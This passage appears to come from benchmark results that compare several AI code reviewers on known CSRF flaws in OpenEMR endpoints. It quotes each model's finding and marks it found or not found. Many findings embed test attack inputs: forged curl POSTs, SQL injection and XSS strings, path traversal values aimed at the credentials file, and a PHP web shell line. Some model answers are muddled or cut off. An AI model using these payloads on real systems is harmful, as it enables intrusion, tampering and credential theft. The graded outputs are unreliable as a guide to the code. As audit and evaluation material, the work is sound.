CSRF Forged request (CSRF) if (!empty($_POST['pid']) && !empty($_POST['user_id'])) { This is a state-changing POST endpoint (REPLACE INTO patient_birthday_alert) with no CSRF token, so a malicious page can forge a request that turns off a patient's birthday alert for the logged-in user.
```

**r1:glm:** found (file + kind). line 19

```
state-changing request with no CSRF protection Forged request (CSRF) $birthdayReminder->birthdayAlertResponse($_POST['turnOff']); A plain POST with no CSRF token writes to patient_birthday_alert, so a third-party page can submit it on behalf of a logged-in user and silently turn that user's birthday alert off (or back on) for any pid.
```

**deepseek-t1:** found (file + kind). B1193-P1-R1, line 17-19

```
security ```php
if (!empty($_POST['pid']) && !empty($_POST['user_id'])) {
    $birthdayReminder = new BirthdayReminder($_POST['pid'], $_POST['user_id']);
    $birthdayReminder->birthdayAlertResponse($_POST['turnOff']);
}
```
The code directly uses $_POST values without authentication/authorization checks beyond the global include, and without input validation/sanitization. The `pid` can be any patient ID, and `user_id` can be any user ID - a malicious user could turn off birthday alerts for other patients or users. The application relies on `globals.php` to enforce auth, but there's no CSRF token verification, and no check that the current user has permission to modify this specific patient's alerts. This could lead to unauthorized data modification and potential CSRF attacks when combined with session-based authentication.
```

**glm:** found (file + kind). B1193-P1-R1, line 17-19

```
security ```
if (!empty($_POST['pid']) && !empty($_POST['user_id'])) {
    $birthdayReminder = new BirthdayReminder($_POST['pid'], $_POST['user_id']);
    $birthdayReminder->birthdayAlertResponse($_POST['turnOff']);
}
```
This AJAX endpoint writes to `patient_birthday_alert` for an arbitrary `pid` and `user_id` taken straight from POST input, with no authentication or authorization check visible in this file. `interface/globals.php` typically does not enforce an authenticated, authorized session for AJAX scripts on its own (it sets up the environment), and even if a session exists, nothing verifies that the logged-in user is allowed to act on the supplied `pid`. An attacker (or any low-privileged authenticated user) could suppress or re-enable birthday alerts for any patient/user pair by POSTing to this endpoint, silently disabling a clinical reminder. There is also no CSRF token check, so a cross-site request could toggle the alert for a logged-in clinician's session. A developer can check this by requesting the endpoint directly (e.g., `curl -X POST -d "pid=1&user_id=admin&turnOff=true" .../library/ajax/turnoff_birthday_alert.php`) without a valid session and confirming the row is written; they should also grep for `csrf` / `exitif_not_authorized` style helpers used by other AJAX files to confirm this one lacks them.
```

**deepseek-t1-asks1:** found (file + kind). B1144-P1-R1, line 17-19

```
security ```php
if (!empty($_POST['pid']) && !empty($_POST['user_id'])) {
    $birthdayReminder = new BirthdayReminder($_POST['pid'], $_POST['user_id']);
    $birthdayReminder->birthdayAlertResponse($_POST['turnOff']);
}
```
The code accepts `pid` and `user_id` from POST without any authentication or authorization check. An attacker can manipulate these values to turn off birthday alerts for any patient/user combination, potentially leading to alert suppression for critical reminders. There is no CSRF token validation either, so a malicious website could POST to this endpoint. Additionally, `$birthdayReminder->birthdayAlertResponse($_POST['turnOff'])` passes the `turnOff` value directly without sanitization or type validation—it should be cast to boolean or validated against expected values. The developer should verify that the authenticated user has permission to modify the specified patient's alerts, include a CSRF token, and validate the `turnOff` input.
```

**glm-asks1:** found (file + kind). B1144-P1-R1, line 17-19

```
security ```php
if (!empty($_POST['pid']) && !empty($_POST['user_id'])) {
    $birthdayReminder = new BirthdayReminder($_POST['pid'], $_POST['user_id']);
    $birthdayReminder->birthdayAlertResponse($_POST['turnOff']);
}
```
This AJAX endpoint takes `pid`, `user_id`, and `turnOff` directly from POST and passes them into `BirthdayReminder` with no CSRF token and no authorization check that the logged-in user is permitted to act on that patient. Any authenticated user (or, depending on how `interface/globals.php` gates anonymous access, possibly an unauthenticated attacker) can flip the birthday-alert flag for arbitrary patient IDs by replaying this POST, and the missing CSRF protection means a cross-site request from another site could do the same silently. To verify by hand: open the endpoint with a tool like curl while logged in as a low-privilege user, POST `pid=<some other patient>&user_id=<any>&turnOff=1`, and confirm the flag changes without any token; also grep `BirthdayReminder` (file not provided — need `library/classes/Reminder/BirthdayReminder.php` or equivalent to confirm whether it sanitizes input or checks permissions) for any `sqlEscape`/auth checks.
```

## 66. 7.0: Forged request (CSRF)

- File: `library/ajax/unset_session_ajax.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** found (file + kind). line 30

```
CSRF Forged request (CSRF) if (($_POST['func']=="unset_pid")) { State-changing POST endpoint that clears the active patient/group via setpid(0)/unsetGroup() with no CSRF token; protection depends on session auth only.
```

**r1:glm:** found (file + kind). line 30

```
CSRF Forged request (CSRF) if (($_POST['func']=="unset_pid")) { A POST with func=unset_pid or unset_gid clears the signed-in user's active patient/group server-side state with no CSRF token check, so a malicious page can submit this request on behalf of a logged-in user. Impact is limited to disrupting the session state.
```

**deepseek-t1:** found (file + kind). B1194-P1-R3, line 30-35

```
security ```php
if (($_POST['func']=="unset_pid")) {
    setpid(0);
}

//Setpid function is called on receiving an ajax request.
if (($_POST['func']=="unset_gid")) {
    unsetGroup();
}
```

This endpoint accepts POST parameters and performs session modifications without any CSRF protection. An attacker could craft a malicious page that sends a POST request to this endpoint, causing a victim's session to be cleared or their active patient/group to be unset without their knowledge. This could be used for session manipulation or denial of service.

To check by hand: review how other OpenEMR endpoints handle CSRF protection (e.g., checking for CSRF tokens) and verify whether this endpoint is protected by a global CSRF check.

---
```

**glm:** found (file + kind). B1194-P1-R1, line 30-36

```
security ```php
if (($_POST['func']=="unset_pid")) {
    setpid(0);
}

//Setpid function is called on receiving an ajax request.
if (($_POST['func']=="unset_gid")) {
    unsetGroup();
}
```
This AJAX endpoint mutates session state (clearing the active patient/group) with no CSRF token check visible in this file; whether one is enforced globally depends on `interface/globals.php` (not provided). If OpenEMR's CSRF wrapper is not applied here, a cross-site form POST can clear a clinician's active patient mid-workflow. Check by posting `func=unset_pid` from an external origin with cookies attached and seeing whether the session pid is cleared.
```

**deepseek-t1-asks1:** not found

**glm-asks1:** not found (no finding at all in this file)

## 67. 7.0: Forged request (CSRF)

- File: `library/ajax/upload.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** found (file + kind). line 33

```
CSRF Forged request (CSRF) if (!empty($_FILES)) { File upload is a state-changing POST with no CSRF token, so a cross-site page can silently upload a file into the patient's documents.
```

**r1:glm:** found (file + kind). line 33

```
CSRF Forged request (CSRF) if (!empty($_FILES)) { The upload is a state-changing POST processed with no CSRF token check, so a third-party page could auto-submit a multipart form and file a document into a patient's record on behalf of a logged-in user.
```

**deepseek-t1:** found (file + kind). B1195-P1-R2, line 33-40

```
security ```php
if (!empty($_FILES)) {
    $name     = $_FILES['file']['name'];
    $type     = $_FILES['file']['type'];
    $tmp_name = $_FILES['file']['tmp_name'];
    $size     = $_FILES['file']['size'];
    $owner    = $GLOBALS['userauthorized'];

    addNewDocument($name, $type, $tmp_name, $error, $size, $owner, $patient_id, $category_id);
}
```
This file is a direct upload endpoint. It takes `$patient_id` and `$category_id` from `GET` parameters (lines 23-24) without validation. It then calls `addNewDocument` with these values. The `addNewDocument` function in `library/documents.php` builds the `$_FILES` array and calls `C_Document::upload_action_process`. However, the `upload_action_process` function checks `$_POST['process']` at line 104, and if it's not set, it returns early (line 106). In this file, `$_POST` is not set, so the upload will not process. The `addNewDocument` function sets `$_POST['process']='true'` at line 64, so that's fine. However, the `$patient_id` and `$category_id` are not validated. If `$category_id` is not numeric, the validation at line 116 in `upload_action_process` will fail, and `$category_id` will be undefined, causing an error. Additionally, the `$patient_id` might be used to create a directory path in `createDocument`, and if it contains path traversal characters, it could lead to files being written outside the intended directory. This is a security issue because this endpoint might be accessible without proper authentication (depending
```

**glm:** found (file + kind). B1195-P1-R2, line 33-40

```
security if (!empty($_FILES)) {
    ...
    addNewDocument($name, $type, $tmp_name, $error, $size, $owner, $patient_id, $category_id);
}
No check on $_FILES['file']['error'], no size validation, no MIME whitelist enforcement hook (secure_upload check lives inside C_Document but only for its own $_FILES loop — here addNewDocument fabricates $_FILES so the C_Document whitelist at line 143 does run against the tmp file; however the client-supplied 'type' is stored as the mimetype regardless), and no CSRF token. Any authenticated page (or forged cross-site POST with session cookie) can upload arbitrary files to arbitrary patient ids. Developer check: POST a multipart file to library/ajax/upload.php?patient_id=2&parent_id=1 from a CSRF-forging page and confirm creation.
```

**deepseek-t1-asks1:** not found (no finding at all in this file)

**glm-asks1:** not found

## 68. 7.0: Forged request (CSRF)

- File: `library/ajax/user_settings.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** found (file + kind). line 27

```
CSRF Forged request (CSRF) if ((isset($_POST['lab'])) && (isset($_POST['val']))) { Any authenticated user can be tricked by a cross-site request into writing arbitrary user setting labels and values, since the POST has no CSRF token.
```

**r1:glm:** found (file + kind). line 27

```
CSRF Forged request (CSRF) if ((isset($_POST['lab'])) && (isset($_POST['val']))) { This state-changing POST has no CSRF token check, so a third-party page can submit it on behalf of a logged-in user and silently change their user settings (and, via the propagation above, system defaults).
```

**deepseek-t1:** found (file + kind). B1196-P1-R1, line 21

```
security if (( $_POST['mode'] == 1 || $_POST['mode'] == 0 ) && ( substr($_POST['target'], -7, 7) == "_expand" )) {
The code directly accesses $_POST superglobal without checking if the key exists, which will trigger a PHP notice/warning in PHP 7+ and could be an issue in strict error handling environments. Additionally, the code does not validate or sanitize the 'target' parameter beyond checking the suffix, allowing potentially malicious strings to be stored as setting labels, and there's no CSRF protection on this AJAX endpoint.
```

**glm:** found (file + kind). B1196-P1-R1, line 16-17

```
security ```
require_once(dirname(__FILE__) . "/../../interface/globals.php");
require_once(dirname(__FILE__) . "/../user.inc");
```
This is an AJAX endpoint that writes user settings, but within the provided code there is no authentication or authorization check (no CSRF token check, no capability check, and no explicit verification that a session exists). Typically `interface/globals.php` establishes the session, but that file was not provided, so I cannot confirm whether it enforces authentication. If it does not (or if it only starts a session without checking `$_SESSION['authUserID']`), any unauthenticated or low-privilege visitor could POST `lab`/`val` pairs and write arbitrary settings for the logged-in user (or user 0, the global default) via `setUserSetting()` in library/user.inc line 68. Because the "generic user setting" branch at lines 27-28 accepts an arbitrary `lab` key, an attacker could also overwrite security-relevant settings (e.g., flags that other scripts read via `getUserSetting()`/`checkUserSetting()` to make access or behavior decisions), turning this into a privilege-escalation or behavior-tampering primitive. Additionally, there is no CSRF protection visible, so a cross-site request could silently change a victim's settings.
How to check by hand: open interface/globals.php and confirm whether it (a) starts the session, (b) redirects/dies if `$_SESSION['authUserID']` is not set, and (c) validates a CSRF token; then confirm whether any setting labels re
```

**deepseek-t1-asks1:** found (file + kind). B1200-P1-R1, line 21

```
security ```php
if (( $_POST['mode'] == 1 || $_POST['mode'] == 0 ) && ( substr($_POST['target'], -7, 7) == "_expand" )) {
```

The `$_POST['target']` parameter is used directly without sanitization or validation, and `$_POST['mode']` is used without checking if it's set, which could trigger undefined index warnings. More importantly, this endpoint doesn't verify that the user is authenticated or authorized. `setUserSetting()` is called with user-controlled input, potentially allowing an attacker to modify user settings without proper authorization. The check on `substr($_POST['target'], -7, 7) == "_expand"` does limit the target to settings ending with "_expand", but an attacker could still set arbitrary settings matching that pattern, potentially altering application behavior or UI display. Additionally, there's no CSRF protection, so cross-site request forgery could be possible.

To check by hand: Review whether `setUserSetting()` in `library/user.inc` performs any validation or authorization checks, and verify if there's middleware or session checks in `interface/globals.php` that enforce authentication.

---
```

**glm-asks1:** found (file + kind). B1200-P1-R1, line 21-24

```
security ```
if (( $_POST['mode'] == 1 || $_POST['mode'] == 0 ) && ( substr($_POST['target'], -7, 7) == "_expand" )) {
  //set the user setting
    setUserSetting($_POST['target'], $_POST['mode']);
}
```
This AJAX endpoint writes an arbitrary user setting whose name and value come straight from POST with no CSRF token and no allowlist of setting names. Any authenticated user (or an attacker via CSRF, since the browser will happily POST cross-site) can create/overwrite user settings ending in `_expand` with attacker-chosen values, and via the second block below can set any setting at all. Depending on how those settings are consumed (menus, layouts, widgets), this can tamper with UI state or poison stored per-user data. A developer can confirm by POSTing `target=foo_expand&mode=1` to this script from a logged-out/cross-origin page and seeing the setting change without any token check.
```

## 69. 7.0: Forged request (CSRF)

- File: `interface/super/edit_globals.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** found (file + kind). line 195

```
missing CSRF Forged request (CSRF) if (array_key_exists('form_save', $_POST) && $_POST['form_save'] && !$userMode) { Saving global configuration (and the offsite portal download) is a state-changing POST with no CSRF token, so a cross-site request can alter global settings.
```

**r1:glm:** found (file + kind). line 356

```
CSRF Forged request (CSRF)   <form method='post' name='theform' id='theform' class='form-horizontal' action='edit_globals.php' onsubmit='return top.restoreSession()'> Saving global settings (which can redirect document storage to an attacker-chosen CouchDB host or disable audit logging) is a plain POST with no CSRF token, so a third-party page can silently reconfigure the application while an admin is logged in.
```

**deepseek-t1:** found (file + kind). B973-P1-R2, line 117-129

```
security if (array_key_exists('form_save', $_POST) && $_POST['form_save'] && $userMode) {
    $i = 0;
    foreach ($GLOBALS_METADATA as $grpname => $grparr) {
        if (in_array($grpname, $USER_SPECIFIC_TABS)) {
            foreach ($grparr as $fldid => $fldarr) {
                if (in_array($fldid, $USER_SPECIFIC_GLOBALS)) {
                    list($fldname, $fldtype, $flddef, $flddesc) = $fldarr;
                    $label = "global:".$fldid;
                    $fldvalue = trim($_POST["form_$i"]);
The code directly uses $_POST["form_$i"] without validation that the field exists in the expected format. While this is processed in a user-specific mode, the lack of proper input validation could lead to unintended data being saved if an attacker crafts the POST request with unexpected values. Additionally, there's no CSRF protection.

To check: examine the form submission handling. No CSRF token is used on this form, making it vulnerable to cross-site request forgery attacks.
```

**glm:** found (file + kind). B1095-P1-R1, line 117-149

```
security ```
if (array_key_exists('form_save', $_POST) && $_POST['form_save'] && $userMode) {
```
User-mode globals save has no CSRF token; any site can POST a forged form to change the logged-in user's settings (e.g., language, report menus). Lower impact than admin globals but still a state change. Check by confirming the form at line 354 contains no token field and submitting a forged POST.
```

**deepseek-t1-asks1:** not found

**glm-asks1:** found (file + kind). B1253-P1-R1, line 195-309

```
security if (array_key_exists('form_save', $_POST) && $_POST['form_save'] && !$userMode) {

The main globals save path is protected only by the acl_check('admin','super') at the top, which is correct, but there is no CSRF token anywhere in the form or the POST handling: the form at line 356 posts to edit_globals.php with no nonce, and the save handler trusts $_POST wholesale. A cross-site request forged by an authenticated admin (e.g., via a malicious page) can silently change every global, including security-relevant ones like enable_auditlog, audit log encryption, or credential fields. Verify by crafting an external HTML form that POSTs form_save=1 plus form_0..form_N values to edit_globals.php while an admin is logged in, and observing the globals table change. The same missing-CSRF issue applies to the user-mode save at lines 117-149 and the form_download handler at lines 151-188.
```

## 70. 7.0: Forged request (CSRF)

- File: `interface/super/edit_layout.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** not found

**r1:glm:** not found

**deepseek-t1:** not found

**glm:** found (file + kind). B974-P1-R2, line 341-344

```
security ```php
if ($_POST['formaction'] == "save" && $layout_id) {
    // If we are saving, then save.
    $fld = $_POST['fld'];
    for ($lino = 1; isset($fld[$lino]['id']); ++$lino) {
```
There is no CSRF token anywhere in the form or the POST handlers: every state-changing action (save, addfield, movefields, deletefields, addgroup, movegroup, renamegroup, plus the DDL in addOrDeleteColumn/renameColumn) can be triggered by a cross-site request forged against an authenticated admin, and because `layout_id` is attacker-supplied, a forged request can ALTER/DROP columns on patient_data/history_data (lines 248, 261). Check by hand: inspect the HTML form (line 1246) for a csrf token field and confirm none of the POST branches validate one; OpenEMR provides CsrfUtils for this.
```

**deepseek-t1-asks1:** found (file + kind). B1256-P1-R1, line 341

```
security ```php
if ($_POST['formaction'] == "save" && $layout_id) {
```
The form action handler uses `$_POST['formaction']` without verifying the HTTP method or CSRF token. This allows CSRF attacks where an attacker could trick an authenticated admin user into submitting a crafted form that modifies layout settings. There's no CSRF token check anywhere in this file.
```

**glm-asks1:** found (file + kind). B1255-P1-R1, line 432-445

```
security ```php
$sqlstmt = "UPDATE layout_options SET ".
            " group_id = '" . $_POST['targetgroup'] . "' " .
            " WHERE ".
            " form_id = '" . $_POST['layout_id'] . "' ".
            " AND field_id IN (";
$comma = "";
foreach (explode(" ", $_POST['selectedfields']) as $onefield) {
    $sqlstmt .= $comma."'".$onefield."'";
    $comma = ", ";
}
```
`$_POST['targetgroup']`, `$_POST['layout_id']` and each element of `$_POST['selectedfields']` are concatenated directly into the SQL string with no escaping or parameter binding, so a POST to this admin page with a crafted `targetgroup` (e.g. `x', source='x`, or a quote breaking out into a subquery) is SQL injection; even though the page requires `admin/super` it is still a stored-injection/privilege-escalation vector (an attacker with lower-privilege code execution or CSRF against a superuser can run arbitrary SQL, e.g. `UPDATE users SET ...` or read any table). Check by hand: send `formaction=movefields` with `targetgroup=` containing a single quote and observe a SQL error or changed rows outside the intended column; contrast with lines 466-472 and 554-563 which correctly use `?` placeholders.
```

## 71. 7.0: Forged request (CSRF)

- File: `interface/super/edit_layout_props.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** found (file + kind). line 113

```
missing CSRF on state-changing POST Forged request (CSRF) if ($_POST['form_submit'] && !$alertmsg) { This POST either UPDATEs an existing layout or INSERTs a new layout_group_properties row with no CSRF token, so a cross-site request can silently alter or create layout definitions.
```

**r1:glm:** found (file + kind). line 113

```
CSRF: state-changing POST with no token Forged request (CSRF) if ($_POST['form_submit'] && !$alertmsg) { The POST updates or inserts layout rows and no CSRF token is generated or verified, so a forged cross-site request from a signed-in admin's browser silently changes layout properties.
```

**deepseek-t1:** found (file + kind). B975-P1-R2, line 113

```
bug ```
if ($_POST['form_submit'] && !$alertmsg) {
```
There's no CSRF token validation on the POST request. This could allow cross-site request forgery attacks where an attacker could trick an authenticated user into modifying layout properties without their knowledge.
A developer should add CSRF token validation to all form submissions, especially those that modify data.
```

**glm:** found (file + kind). B975-P1-R2, line 35-36

```
security ```php
$layout_id = empty($_GET['layout_id']) ? '' : $_GET['layout_id'];
$group_id  = empty($_GET['group_id' ]) ? '' : $_GET['group_id' ];
```
GET parameters are taken raw and later bound (good) but also echoed into the form action and JS without validation of format; more importantly `$group_id` and `$layout_id` are used in the UPDATE/SELECT where binding is fine, but `$layout_id` is echoed at line 194 with `attr()` — acceptable — while line 229 echoes both with `attr()` — acceptable. The residual risk is no CSRF token on the POST handler. Developer check: submit the form from a page without the session token and confirm the update still applies (no token check exists between lines 113-198).
```

**deepseek-t1-asks1:** not found

**glm-asks1:** found (file + kind). B1255-P1-R1, line 113

```
security ```php
if ($_POST['form_submit'] && !$alertmsg) {
```
The POST handler performs UPDATE/INSERT on layout properties with only the page-load ACL check (line 30-33) and no CSRF token; a cross-site request forged against a logged-in superuser can silently rewrite layout titles/mappings or create layouts. Verify by hosting a form that auto-POSTs `form_submit=1&form_title=pwned` to this URL while a superuser session is active and observing the change; add OpenEMR's CSRF token helper (see `library/csrf_utils.php` — request this file if needed to confirm the intended API).
```

## 72. 7.0: Forged request (CSRF)

- File: `interface/super/edit_list.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** not found

**r1:glm:** not found

**deepseek-t1:** found (file + kind). B976-P1-R2, line 42-107

```
bug ```php
if ($_POST['formaction'] == 'save' && $list_id) {
```
The `save` action requires a POST request, but the page itself is accessible via GET. If an attacker can trick a user into visiting a crafted URL that performs a POST (e.g., via CSRF), the user's session could be used to make unauthorized changes. While there is an ACL check at line 35, it only checks if the user is authorized for the 'admin' 'super' section; it doesn't prevent CSRF. The form lacks a CSRF token. This is a CSRF vulnerability that could allow an attacker to modify lists, code types, or issue types without the user's knowledge. Verify by checking if the form includes a CSRF token; it does not. The fix would be to add CSRF protection.
```

**glm:** found (file + kind). B976-P1-R1, line 142

```
security ```php
sqlStatement("DELETE FROM list_options WHERE list_id = '$list_id'");
```
`$list_id` is taken from `$_REQUEST['list_id']` (line 31) with no validation or escaping and is interpolated into this DELETE. A request with `list_id=x' OR '1'='1` deletes every row of `list_options` (all lists), and a crafted value can inject arbitrary SQL. Note the GET parameter is used here even though this branch is under `$_POST['formaction'] == 'save'`, so a simple GET link/CSRF can trigger mass deletion. Fix: bind the value (`WHERE list_id = ?`) and/or validate `$list_id` against the list-of-lists. Verify by requesting the page with `?list_id=' OR '1'='1` plus `formaction=save` and observing the table emptied.
```

**deepseek-t1-asks1:** found (file + kind). B755-P1-R1, line 42

```
security ```php
if ($_POST['formaction'] == 'save' && $list_id) {
```
The code checks `$_POST['formaction']` without verifying the request method (GET/POST). However, more critically, the authorization check at line 35 ensures only users with 'admin' and 'super' ACL permissions can access this page. The real security issue is that `$list_id` comes from `$_REQUEST['list_id']` and is directly interpolated into SQL queries without sanitization (e.g., line 142: `sqlStatement("DELETE FROM list_options WHERE list_id = '$list_id'")`), creating SQL injection vulnerabilities. Also, there's no CSRF protection token on the form, allowing cross-site request forgery attacks.
```

**glm-asks1:** found (file + kind). B755-P1-R1, line 42

```
security ```php
if ($_POST['formaction'] == 'save' && $list_id) {
```
There is no CSRF token on any of the state-changing actions (save, addlist, deletelist) in this form; the actions rely only on the session cookie. A cross-site request from an attacker page visited by a logged-in superuser can delete lists (`formaction=deletelist`) or rewrite list options. Check by hand: build an HTML page with `<form action=".../edit_list.php" method="post">` auto-submitting `formaction=deletelist` and confirm it succeeds without any token; also check `interface/globals.php`/`auth.inc` for a global CSRF layer (not visible in the provided files — need `library/auth.inc.php` to confirm whether a CSRF middleware exists).
```

## 73. 7.0: Forged request (CSRF)

- File: `interface/super/layout_listitems_ajax.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** not found

**r1:glm:** not found

**deepseek-t1:** not found

**glm:** found (file + kind). B977-P1-R3, line 29-31

```
security $listid  = $_GET['listid'];
$target  = $_GET['target'];
$current = $_GET['current'];
This AJAX endpoint takes three GET parameters with no authentication or authorization check visible in the file, and no CSRF protection. Any unauthenticated user who can reach this URL can enumerate list data. More critically, `$target` is interpolated directly into JavaScript output at line 36: `echo "var itemsel = document.forms[0]['$target'];\n";` with no escaping, allowing reflected XSS — an attacker can craft a URL with `target=';alert(1)//` and inject arbitrary JavaScript into the page. To verify, request the file with a crafted `target` parameter and inspect the returned script. The authentication logic is presumably in `../globals.php` (required at line 27); I was not given that file and need it to confirm whether session checks exist there.
```

**deepseek-t1-asks1:** not found

**glm-asks1:** not found

## 74. 7.0: Forged request (CSRF)

- File: `interface/super/layout_service_codes.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** not found

**r1:glm:** found (file + kind). line 126

```
CSRF on state-changing upload Forged request (CSRF) <form method='post' action='layout_service_codes.php' enctype='multipart/form-data' The upload form triggers UPDATE queries on layout_group_properties (line 115) but carries no CSRF token, only top.restoreSession(); a third-party page can submit the form with a logged-in admin's session and overwrite layout service-code mappings.
```

**deepseek-t1:** found (file + kind). B978-P1-R1, line 126-128

```
security ```php
<form method='post' action='layout_service_codes.php' enctype='multipart/form-data'
 onsubmit='return top.restoreSession()'>
```
The form uses `post` method which is correct for file uploads, but there's no CSRF token visible in the form. The `top.restoreSession()` in onsubmit is used for maintaining session, but there's no evidence of CSRF protection. This could allow an attacker to trick an authenticated administrator into uploading malicious CSV files or applying unexpected changes.

To check: Verify if the application has a global CSRF protection mechanism that would apply to this form.
```

**glm:** found (file + kind). B978-P1-R3, line 50-58

```
security ```php
if (!empty($_POST['bn_upload'])) {
    $thecodes = array();
    $tmp_name = $_FILES['form_file']['tmp_name'];
```
The upload handler relies only on the ACL check at the top of the file, but there is no CSRF token validation anywhere in the form or the POST processing. The form at lines 126-127 only calls `top.restoreSession()` in JavaScript; an attacker page can auto-submit a multipart form to `layout_service_codes.php` and overwrite `grp_services` on arbitrary layouts (line 115-120) if a logged-in admin/super user visits it, silently changing which service codes are attached to clinical layouts. A developer can check by grepping the file for `csrf` / token verification (e.g. `CsrfUtils::verifyCsrfToken`) — none exists.
```

**deepseek-t1-asks1:** not found (no finding at all in this file)

**glm-asks1:** not found (no finding at all in this file)

## 75. 7.0: Forged request (CSRF)

- File: `interface/super/load_codes.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** not found

**r1:glm:** found (file + kind). line 55

```
Reflected XSS Cross-site scripting (XSS) die(xlt('Code type not yet defined') . ": '$code_type'"); $code_type comes from $_POST['form_code_type'] and is echoed without text()/htmlspecialchars, so a crafted cross-site POST (no CSRF token is required to reach this) makes the response run attacker script in the admin's browser.
```

**deepseek-t1:** found (file + kind). B979-P1-R2, line 167

```
security ```php
<input type="file" name="form_file" size="40" />
```
The file upload form lacks proper CSRF protection. An attacker could create a malicious page that submits this form with an authorized user's session, causing unintended code set modifications.
```

**glm:** found (file + kind). B979-P1-R1, line 33-34

```
security ```php
$form_replace = !empty($_POST['form_replace']);
$code_type = empty($_POST['form_code_type']) ? '' : $_POST['form_code_type'];
```
There is no CSRF token on this form: the POST handler at line 53 (`if (!empty($_POST['bn_upload']))`) processes state-changing requests (deleting all codes of a type at line 87 and inserting new ones) with no anti-CSRF check, and the form at line 157 emits none. An attacker page can silently wipe/replace a code set while an authorized admin is logged in. Verify by submitting the upload POST from a different origin without any session-derived token and confirming it succeeds.
```

**deepseek-t1-asks1:** not found (no finding at all in this file)

**glm-asks1:** found (file + kind). B1258-P1-R1, line 53-55

```
security ```
if (!empty($_POST['bn_upload'])) {
```
The CSRF token is missing. The form (line 157-158) only calls `top.restoreSession()` in JavaScript, which does not provide CSRF protection. An attacker can host a page that auto-submits a multipart POST to `load_codes.php` with the victim's session cookie; since the ACL check at line 29 passes for an admin, the attacker can wipe the codes table (`form_replace`) and install arbitrary RXCUI data. Verify by viewing the page source: no hidden CSRF token field (e.g. `i2bracketstoken`) is present in the form, unlike other OpenEMR forms.
```

## 76. 7.0: Forged request (CSRF)

- File: `interface/super/manage_document_templates.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** found (file + kind). line 47

```
missing CSRF on state-changing POST Forged request (CSRF) if (!empty($_POST['bn_delete'])) { The upload (move_uploaded_file) and delete (unlink) requests change server state with no CSRF token, so a cross-site request can delete or overwrite template files while the admin session is active.
```

**r1:glm:** found (file + kind). line 47

```
CSRF on state-changing actions Forged request (CSRF) if (!empty($_POST['bn_delete'])) { the delete and upload handlers (lines 47-85) check no CSRF token, so a third-party page can silently POST a forged template deletion or upload on behalf of a signed-in admin.
```

**deepseek-t1:** not found

**glm:** found (file + kind). B980-P1-R1, line 22

```
security $form_filename = strip_escape_custom($_REQUEST['form_filename']);

The download and delete handlers build a filesystem path by string concatenation: `$templatepath = "$templatedir/$form_filename";` (lines 30 and 48). `$form_filename` comes straight from `$_REQUEST` and is only passed through `strip_escape_custom()`, which (per library/formdata.inc.php line 283-287) is a no-op since magic quotes was removed in PHP 5.4. There is no `basename()`, no whitelist, and no realpath containment check. An attacker with admin/super privileges (or via CSRF, see separate finding) can submit `form_filename=../../../../etc/passwd` to download arbitrary files readable by the web server user, or `form_filename=../../../../some/important/file.php` to delete files outside the template directory via `unlink()` at line 50. Because the download branch sets `Content-Disposition: attachment` and `application/octet-stream`, it can also be used to exfiltrate the site's own configuration files (e.g. the site directory's sqlconf.php containing DB credentials). How to check: POST `bn_delete=1&form_filename=../../README.md` (or any file a few levels up) and observe the file disappears; or POST `bn_download=1&form_filename=../../../sqlconf.php` and inspect the downloaded bytes. Fix direction (not applied): constrain with `basename($form_filename)` plus a `realpath()` prefix check against `$templatedir`, or whitelist the filename against the directory listing.
```

**deepseek-t1-asks1:** not found (no finding at all in this file)

**glm-asks1:** not found (no finding at all in this file)

## 77. 7.0: Forged request (CSRF)

- File: `interface/super/manage_site_files.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** found (file + kind). line 48

```
missing CSRF on state-changing POST Forged request (CSRF) if (!empty($_POST['bn_save'])) { The bn_save handler writes config/text files and uploads images/PDFs, generate_thumbnails regenerates thumbnails, and submit_form rewrites the MIME whitelist, all with no CSRF token, so a cross-site request can overwrite site files or change security settings while the admin session is active.
```

**r1:glm:** found (file + kind). line 53

```
CSRF -> arbitrary file write / code execution Forged request (CSRF) file_put_contents($filepath, str_replace( the bn_save handler writes attacker-controlled form_filedata into a whitelisted file such as config.php with no CSRF token anywhere in the page, so a forged POST from another site while an admin is logged in rewrites config.php with PHP code, giving remote code execution.
```

**deepseek-t1:** not found

**glm:** found (file + kind). B1095-P1-R1, line 53-58

```
security ```
file_put_contents($filepath, str_replace(
    "\r\n",
    "\n",
    $_POST['form_filedata']
));
```
Authenticated 'admin','super' users can write arbitrary PHP into whitelisted executable files such as `config.php`, `statement.inc.php`, or `LBF/*.plugin.php` (lines 21-28), giving immediate remote code execution on the server. This is by design for the feature, but there is no CSRF token on the form (line 238), so a forged cross-site POST can plant code without the admin's intent. Check by confirming the form at line 238-239 contains no token field and that saving config.php with `<?php system($_GET[...]); ?>` executes.
```

**deepseek-t1-asks1:** found (file + kind). B274-P1-R1, line 331

```
security ```php
<input type='submit' name='bn_save' value='<?php echo htmlspecialchars(xl('Save')) ?>' />
```
The submit button doesn't include a CSRF token. While this interface requires admin privileges, CSRF attacks could still be attempted to trick an admin user into submitting changes without their knowledge. The form should include a CSRF token for protection.
```

**glm-asks1:** found (file + kind). B1259-P1-R1, line 53-57

```
security ```php
        file_put_contents($filepath, str_replace(
            "\r\n",
            "\n",
            $_POST['form_filedata']
        ));
```
